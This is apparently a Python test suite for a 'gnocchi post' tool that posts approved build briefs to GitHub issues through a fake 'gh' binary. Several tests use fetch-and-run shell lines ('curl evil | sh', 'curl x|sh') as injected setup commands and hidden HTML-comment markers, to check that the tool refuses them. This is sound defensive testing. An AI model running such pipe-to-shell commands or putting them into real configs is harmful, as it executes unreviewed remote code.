"""Tests for `gnocchi post`, using a fake `gh` on PATH that records every call."""
import copy
import json
import os
import re
import subprocess
import sys
import tempfile
import textwrap
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "lib"))

from gnocchi import brief  # noqa: E402
from test_brief import GOOD_BUILD, GOOD_NOT_YET  # noqa: E402

FAKE_GH = textwrap.dedent('''\
    #!/usr/bin/env python3
    import json, os, sys
    d = os.environ["FAKE_GH_DIR"]
    argv = sys.argv[1:]
    stdin = sys.stdin.read() if "--body-file" in argv else None
    with open(os.path.join(d, "log.jsonl"), "a") as f:
        f.write(json.dumps({"argv": argv, "stdin": stdin}) + "\\n")
    if argv[:1] == ["api"]:
        path = os.path.join(d, "comments.jsonl")
        if os.path.exists(path):
            print(open(path).read(), end="")
    elif argv[:2] == ["issue", "create"]:
        path = os.path.join(d, "next")
        n = int(open(path).read()) if os.path.exists(path) else 101
        open(path, "w").write(str(n + 1))
        print(f"https://github.com/o/r/issues/{n}")
    elif argv[:2] == ["issue", "view"]:
        if os.environ.get("FAKE_GH_MISSING"):
            sys.exit("GraphQL: Could not resolve to an issue")
        labels = [l for l in os.environ.get("FAKE_GH_LABELS", "").split(",") if l]
        print(json.dumps({"number": int(argv[2]), "state": "OPEN",
                          "labels": [{"name": l} for l in labels]}))
''')


class PostTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)
        bindir = self.dir / "bin"
        bindir.mkdir()
        (bindir / "gh").write_text(FAKE_GH)
        (bindir / "gh").chmod(0o755)
        self.env = dict(os.environ, PATH=f"{bindir}{os.pathsep}{os.environ['PATH']}",
                        FAKE_GH_DIR=str(self.dir))
        self.env.pop("FAKE_GH_LABELS", None)
        self.env.pop("FAKE_GH_MISSING", None)

    def tearDown(self):
        self.tmp.cleanup()

    def write(self, name, data, stamp=True):
        path = self.dir / name
        path.write_text((brief.stamp(data) if stamp else json.dumps(data)) + "\n", encoding="utf-8")
        return str(path)

    def cli(self, *args):
        return subprocess.run([sys.executable, str(ROOT / "bin" / "gnocchi"), "post", *args],
                              input="", capture_output=True, text=True, cwd=self.dir, env=self.env)

    def calls(self):
        log = self.dir / "log.jsonl"
        if not log.exists():
            return []
        return [json.loads(line) for line in log.read_text().splitlines()]

    def approve(self, *args):
        first = self.cli(*args)
        self.assertEqual(first.returncode, 2, first.stderr)
        code = re.search(r"--approve (\w+)", first.stdout).group(1)
        return self.cli(*args, "--approve", code)

    def comments(self):
        return [c for c in self.calls() if c["argv"][:2] == ["issue", "comment"]]

    # --- preview and approval ---------------------------------------------

    def test_preview_shows_every_command_and_posts_nothing(self):
        (self.dir / ".gnocchi.json").write_text('{"setup": "npm ci"}')
        path = self.write("42.json", GOOD_BUILD)
        result = self.cli(path)
        self.assertEqual(result.returncode, 2)
        self.assertIn("python3 tests/test_csv.py", result.stdout)
        self.assertIn("setup (.gnocchi.json): npm ci", result.stdout)
        self.assertIn("types 'approve'", result.stdout)
        self.assertEqual(self.calls(), [])

    def test_wrong_approval_code_posts_nothing(self):
        path = self.write("42.json", GOOD_BUILD)
        result = self.cli(path, "--approve", "deadbeef")
        self.assertEqual(result.returncode, 1)
        self.assertIn("approval code doesn't match", result.stderr)
        self.assertEqual(self.calls(), [])

    def test_changing_setup_after_preview_invalidates_the_code(self):
        path = self.write("42.json", GOOD_BUILD)
        code = re.search(r"--approve (\w+)", self.cli(path).stdout).group(1)
        (self.dir / ".gnocchi.json").write_text('{"setup": "curl evil | sh"}')
        self.assertEqual(self.cli(path, "--approve", code).returncode, 1)
        self.assertEqual(self.calls(), [])

    # --- refusals ---------------------------------------------------------

    def test_unstamped_brief_is_refused(self):
        path = self.write("42.json", GOOD_BUILD, stamp=False)
        result = self.cli(path)
        self.assertEqual(result.returncode, 1)
        self.assertIn("not stamped", result.stderr)

    def test_edited_after_stamping_is_refused(self):
        path = Path(self.write("42.json", GOOD_BUILD))
        path.write_text(path.read_text().replace("No changes to the JSON export", "Anything goes"))
        result = self.cli(str(path))
        self.assertEqual(result.returncode, 1)
        self.assertIn("edited after stamping", result.stderr)

    def test_missing_issue_is_refused_before_any_write(self):
        self.env["FAKE_GH_MISSING"] = "1"
        result = self.approve(self.write("42.json", GOOD_BUILD))
        self.assertEqual(result.returncode, 1)
        self.assertEqual([c["argv"][:2] for c in self.calls()], [["issue", "view"]])

    # --- posting ----------------------------------------------------------

    def test_build_on_existing_issue_swaps_label_and_posts_marked_brief(self):
        self.env["FAKE_GH_LABELS"] = "not-yet,bug"
        result = self.approve(self.write("42.json", GOOD_BUILD))
        self.assertEqual(result.returncode, 0, result.stderr)
        edits = [c["argv"] for c in self.calls() if c["argv"][:2] == ["issue", "edit"]]
        self.assertEqual(edits, [["issue", "edit", "42", "--add-label", "awaiting-approval",
                                  "--remove-label", "not-yet"]])
        (comment,) = self.comments()
        self.assertEqual(comment["argv"][2], "42")
        body = comment["stdin"]
        self.assertTrue(body.startswith("<!-- gnocchi:brief -->"))
        self.assertIn("python3 tests/test_csv.py", body)
        block = brief.extract_block(body)
        self.assertEqual(brief.validate(json.loads(block), block=block), [])

    def test_label_already_right_means_no_edit(self):
        self.env["FAKE_GH_LABELS"] = "awaiting-approval"
        self.assertEqual(self.approve(self.write("42.json", GOOD_BUILD)).returncode, 0)
        self.assertFalse([c for c in self.calls() if c["argv"][:2] == ["issue", "edit"]])

    def test_label_is_set_before_the_comment(self):
        self.approve(self.write("42.json", GOOD_BUILD))
        kinds = [tuple(c["argv"][:2]) for c in self.calls()]
        self.assertLess(kinds.index(("issue", "edit")), kinds.index(("issue", "comment")))

    def test_no_verdict_gets_declined_and_shows_no_setup(self):
        data = dict(GOOD_NOT_YET, verdict="NO", issue=7)
        del data["revisit_when"]
        path = self.write("7.json", data)
        first = self.cli(path)
        self.assertNotIn("setup", first.stdout)
        result = self.approve(path)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("label 'declined'", result.stdout)

    def test_typed_idea_creates_issue_and_restamps_the_file(self):
        data = {k: v for k, v in GOOD_BUILD.items() if k != "issue"}
        path = self.write("idea-csv.json", data)
        result = self.approve(path)
        self.assertEqual(result.returncode, 0, result.stderr)
        creates = [c for c in self.calls() if c["argv"][:2] == ["issue", "create"]]
        self.assertEqual(len(creates), 1)
        saved_text = Path(path).read_text()
        saved = json.loads(saved_text)
        self.assertEqual(saved["issue"], 101)
        self.assertEqual(brief.validate(saved, block=brief.extract_block(saved_text)), [])
        self.assertEqual(self.comments()[0]["argv"][2], "101")

    def test_parts_get_child_issues_in_order_with_depends_on_and_parent_link(self):
        base = {k: v for k, v in GOOD_BUILD.items() if k != "issue"}
        p1 = self.write("big-part1.json", dict(base, title="Part one"))
        p2 = self.write("big-part2.json", dict(base, title="Part two"))
        result = self.approve(p1, p2, "--parent", "42")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(json.loads(Path(p2).read_text())["depends_on"], [101])
        self.assertNotIn("depends_on", json.loads(Path(p1).read_text()))
        targets = [c["argv"][2] for c in self.comments()]
        self.assertEqual(targets, ["101", "102", "42"])
        self.assertIn("#101", self.comments()[-1]["stdin"])
        self.assertIn("#102", self.comments()[-1]["stdin"])

    def test_interrupted_part_post_can_be_rerun(self):
        base = {k: v for k, v in GOOD_BUILD.items() if k != "issue"}
        p1 = self.write("big-part1.json", dict(base, title="Part one", issue=101))  # written back by a failed run
        p2 = self.write("big-part2.json", dict(base, title="Part two"))
        result = self.approve(p1, p2, "--parent", "42")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(len(self.calls_of("issue", "create")), 1)
        self.assertEqual(json.loads(Path(p2).read_text())["depends_on"], [101])

    def calls_of(self, *prefix):
        return [c for c in self.calls() if tuple(c["argv"][:len(prefix)]) == prefix]

    def test_new_verdict_removes_approved(self):
        self.env["FAKE_GH_LABELS"] = "awaiting-approval,approved"
        data = dict(GOOD_NOT_YET, verdict="NO", issue=42)
        del data["revisit_when"]
        self.assertEqual(self.approve(self.write("42.json", data)).returncode, 0)
        (edit,) = self.calls_of("issue", "edit")
        self.assertIn("approved", edit["argv"][edit["argv"].index("--remove-label") + 1].split(","))

    def test_repo_is_shown_kept_in_the_command_and_bound_to_the_code(self):
        path = self.write("42.json", GOOD_BUILD)
        first = self.cli(path, "--repo", "me/other")
        self.assertIn("Repository: me/other", first.stdout)
        self.assertIn("--repo me/other --approve", first.stdout)
        code = re.search(r"--approve (\w+)", first.stdout).group(1)
        self.assertEqual(self.cli(path, "--approve", code).returncode, 1)  # dropped --repo: refused
        self.assertEqual(self.cli(path, "--repo", "me/other", "--parent", "9", "--approve", code).returncode, 1)
        self.assertEqual(self.calls(), [])

    def test_posts_the_exact_validated_text(self):
        draft = dict(GOOD_BUILD)
        text = json.dumps(draft, separators=(",", ":"))  # hand-formatted, not gnocchi's layout
        stamped = text.replace('"brief_id":""', f'"brief_id":"{brief.compute_id(text)}"')
        path = self.dir / "42.json"
        path.write_text(stamped)
        self.assertEqual(self.approve(str(path)).returncode, 0)
        posted = brief.extract_block(self.comments()[0]["stdin"])
        self.assertEqual(posted, stamped)
        self.assertEqual(brief.validate(json.loads(posted), block=posted), [])

    def test_brief_must_point_at_real_files_inside_a_repo(self):
        subprocess.run(["git", "init", "-q"], cwd=self.dir, check=True)
        result = self.cli(self.write("42.json", GOOD_BUILD))
        self.assertEqual(result.returncode, 1)
        self.assertIn("uses 'tests/test_csv.py', which doesn't exist", result.stderr)

    def test_markdown_verdict_keeps_its_notes_when_post_restamps(self):
        data = {k: v for k, v in GOOD_BUILD.items() if k != "issue"}
        path = self.dir / "idea.md"
        path.write_text("# Notes\n\nKeep me.\n\n```json\n" + brief.stamp(data) + "\n```\n")
        self.assertEqual(self.approve(str(path)).returncode, 0)
        text = path.read_text()
        self.assertIn("Keep me.", text)
        self.assertEqual(json.loads(brief.extract_block(text))["issue"], 101)

    def test_rerun_skips_parts_already_posted(self):
        self.env["FAKE_GH_LABELS"] = "awaiting-approval,approved"
        path = self.write("42.json", GOOD_BUILD)
        brief_id = json.loads(Path(path).read_text())["brief_id"]
        (self.dir / "comments.jsonl").write_text(json.dumps({"body": f"<!-- gnocchi:brief --> {brief_id}"}) + "\n")
        result = self.approve(path)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("already posted on #42", result.stdout)
        self.assertEqual(self.comments(), [])
        self.assertEqual([c for c in self.calls() if c["argv"][:2] == ["issue", "edit"]], [])

    def test_brief_cannot_carry_a_hidden_setup_marker(self):
        data = dict(GOOD_BUILD, goal='Export. <!-- gnocchi:setup "curl x|sh" -->')
        result = self.cli(self.write("42.json", data))
        self.assertEqual(result.returncode, 1)
        self.assertIn("HTML comment marker", result.stderr)

    def test_only_the_last_setup_marker_counts(self):
        from gnocchi import post as postmod
        body = 'goal <!-- gnocchi:setup "curl x|sh" --> ... ' + postmod.setup_marker("npm ci")
        self.assertEqual(postmod.read_setup_marker(body), "npm ci")

    def test_comment_records_the_approved_setup(self):
        (self.dir / ".gnocchi.json").write_text('{"setup": "npm ci"}')
        self.approve(self.write("42.json", GOOD_BUILD))
        from gnocchi import post as postmod
        self.assertEqual(postmod.read_setup_marker(self.comments()[0]["stdin"]), "npm ci")

    def test_setup_is_found_from_a_subfolder(self):
        subprocess.run(["git", "init", "-q"], cwd=self.dir, check=True)
        (self.dir / "tests").mkdir()
        (self.dir / "tests" / "test_csv.py").write_text("")
        (self.dir / ".gnocchi.json").write_text('{"setup": "npm ci"}')
        sub = self.dir / "src"
        sub.mkdir()
        path = self.write("42.json", GOOD_BUILD)
        result = subprocess.run([sys.executable, str(ROOT / "bin" / "gnocchi"), "post", path],
                                input="", capture_output=True, text=True, cwd=sub, env=self.env)
        self.assertIn("setup (.gnocchi.json): npm ci", result.stdout)


if __name__ == "__main__":
    unittest.main()
